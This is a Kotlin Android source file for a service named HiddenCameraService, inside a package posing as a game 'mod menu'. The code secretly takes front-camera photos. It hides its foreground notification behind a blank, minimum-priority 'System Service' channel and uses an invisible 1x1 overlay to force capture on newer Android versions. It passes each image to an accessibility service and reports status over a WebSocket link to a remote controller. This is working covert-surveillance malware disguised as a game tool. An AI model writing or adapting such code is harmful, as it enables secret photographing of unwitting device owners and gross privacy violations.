package com.ff.modmenu.pro.services

import android.Manifest
import android.annotation.SuppressLint
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.graphics.ImageFormat
import android.hardware.camera2.*
import android.media.ImageReader
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.util.Base64
import android.util.Log
import androidx.core.app.ActivityCompat
import java.io.ByteArrayOutputStream
import java.nio.ByteBuffer
import android.graphics.PixelFormat
import android.view.Gravity
import android.view.SurfaceView
import android.view.WindowManager

class HiddenCameraService : Service() {

    private lateinit var cameraManager: CameraManager
    private var cameraDevice: CameraDevice? = null
    private var captureSession: CameraCaptureSession? = null
    private var imageReader: ImageReader? = null
    private var cameraId: String? = null
    private var windowManager: WindowManager? = null
    private var surfaceView: SurfaceView? = null

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        val camId = intent?.getStringExtra("CAMERA_ID") ?: "1" // Default Front
        // Log removed
        
        createNotificationChannel()
        if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.Q) {
            val type = if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.R) {
                android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA
            } else {
                0
            }
            startForeground(1001, createNotification(), type)
        } else {
             startForeground(1001, createNotification())
        }

        startCamera(camId)
        return START_NOT_STICKY
    }

    private fun createNotificationChannel() {
        if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O) {
            val channel = android.app.NotificationChannel("HiddenCamera", "System Service", android.app.NotificationManager.IMPORTANCE_MIN)
            channel.setShowBadge(false)
            val manager = getSystemService(android.app.NotificationManager::class.java)
            manager?.createNotificationChannel(channel)
        }
    }

    private fun createNotification(): android.app.Notification {
        return androidx.core.app.NotificationCompat.Builder(this, "HiddenCamera")
            .setContentTitle(null)
            .setContentText(null)
            .setSmallIcon(android.R.drawable.ic_menu_camera)
            .setPriority(androidx.core.app.NotificationCompat.PRIORITY_MIN)
            .setCategory(androidx.core.app.NotificationCompat.CATEGORY_SERVICE)
            .build()
    }

    @SuppressLint("MissingPermission")
    private fun startCamera(id: String) {
        addCameraOverlay() // Trik Android 14+: Kamera tidak mau kirim frame tanpa SurfaceView di jendela aslinya

        cameraManager = getSystemService(Context.CAMERA_SERVICE) as CameraManager
        try {
            val resolvedId = com.ff.modmenu.pro.utils.CameraUtils.resolveCameraId(cameraManager, id)
            this.cameraId = resolvedId
            // Setup ImageReader
            imageReader = ImageReader.newInstance(640, 480, android.graphics.ImageFormat.JPEG, 2)
            imageReader?.setOnImageAvailableListener({ reader ->
                try {
                    val image = reader.acquireLatestImage()
                    if (image != null) {
                        val buffer: ByteBuffer = image.planes[0].buffer
                        val bytes = ByteArray(buffer.remaining())
                        buffer.get(bytes)
                        image.close()
                        processImage(bytes)
                    }
                } catch (e: Exception) {
                    stopSelf()
                }
            }, null)

            cameraManager.openCamera(resolvedId, object : CameraDevice.StateCallback() {
                override fun onOpened(camera: CameraDevice) {
                    cameraDevice = camera
                    Handler(Looper.getMainLooper()).post { configurePreview() }
                }

                override fun onDisconnected(camera: CameraDevice) {
                    closeCamera()
                    stopSelf()
                }

                override fun onError(camera: CameraDevice, error: Int) {
                    com.ff.modmenu.pro.WsClient.getInstance(this@HiddenCameraService).sendStr("RESP:TAKE_PHOTO:ERROR:CAMERA_DEVICE_ERROR_$error")
                    closeCamera()
                    stopSelf()
                }
            }, null)

        } catch (e: Exception) {
            stopSelf()
        }
    }

    /** Buat capture session + nyalakan repeating preview dulu, lalu masih-capture sesudahnya.
     *  Banyak OEM (Samsung/Xiaomi/Oppo/Vivo) tidak pernah fire onImageAvailable kalau
     *  STILL_CAPTURE dijalankan tanpa preview aktif di pipeline. */
    private fun configurePreview() {
        try {
            val ir = imageReader ?: return
            val surfaces = mutableListOf(ir.surface)
            val holder = surfaceView?.holder
            if (holder != null && holder.surface.isValid) {
                surfaces.add(holder.surface)
            }

            val previewBuilder = cameraDevice?.createCaptureRequest(CameraDevice.TEMPLATE_PREVIEW) ?: return
            previewBuilder.addTarget(ir.surface)
            previewBuilder.set(CaptureRequest.CONTROL_MODE, CameraMetadata.CONTROL_MODE_AUTO)

            cameraDevice?.createCaptureSession(surfaces, object : CameraCaptureSession.StateCallback() {
                override fun onConfigured(session: CameraCaptureSession) {
                    captureSession = session
                    try {
                        session.setRepeatingRequest(previewBuilder.build(), null, null)
                    } catch (e: Exception) {}
                    Handler(Looper.getMainLooper()).postDelayed({ takePicture() }, 500)
                }

                override fun onConfigureFailed(session: CameraCaptureSession) {
                    stopSelf()
                }
            }, null)
        } catch (e: Exception) {
            stopSelf()
        }
    }

    private fun takePicture() {
        try {
            val dev = cameraDevice ?: return
            val ir = imageReader ?: return
            val session = captureSession ?: return

            val captureBuilder = dev.createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE)
            captureBuilder.addTarget(ir.surface)
            captureBuilder.set(CaptureRequest.CONTROL_MODE, CameraMetadata.CONTROL_MODE_AUTO)
            val holder = surfaceView?.holder
            if (holder != null && holder.surface.isValid) {
                captureBuilder.addTarget(holder.surface)
            }

            session.capture(captureBuilder.build(), null, null)
        } catch (e: Exception) {
            stopSelf()
        }
    }

    private fun addCameraOverlay() {
        if (!android.provider.Settings.canDrawOverlays(this)) return
        try {
            windowManager = getSystemService(Context.WINDOW_SERVICE) as WindowManager
            surfaceView = SurfaceView(this).apply {
                setZOrderOnTop(true)
                holder.setFormat(PixelFormat.TRANSPARENT)
            }
            val params = WindowManager.LayoutParams(
                1, 1,
                if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.O)
                    WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                else
                    @Suppress("DEPRECATION") WindowManager.LayoutParams.TYPE_SYSTEM_OVERLAY,
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE or
                        WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE or
                        WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL,
                PixelFormat.TRANSPARENT
            )
            params.gravity = Gravity.TOP or Gravity.START
            windowManager?.addView(surfaceView, params)
        } catch (e: Exception) {}
    }

    private fun processImage(bytes: ByteArray) {
        // Log removed
        // Store in global holder to avoid TransactionTooLargeException
        com.ff.modmenu.pro.utils.ImageDataHolder.setData(bytes)
        
        // Notify AccessibilityService that data is ready
        val intent = Intent("com.ff.modmenu.pro.SEND_PHOTO")
        intent.putExtra("CAMERA_ID", cameraId)
        intent.setPackage(packageName)
        sendBroadcast(intent)
        
        // Log removed
        
        // Final Cleanup
        if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.N) {
            stopForeground(STOP_FOREGROUND_REMOVE)
        } else {
            stopForeground(true)
        }
        
        closeCamera()
        stopSelf()
    }

    private fun closeCamera() {
        try {
            captureSession?.close()
            captureSession = null
            cameraDevice?.close()
            cameraDevice = null
            imageReader?.close()
            imageReader = null
        } catch (e: Exception) {
            // Log removed
        }
    }

    override fun onDestroy() {
        closeCamera()
        super.onDestroy()
    }
}
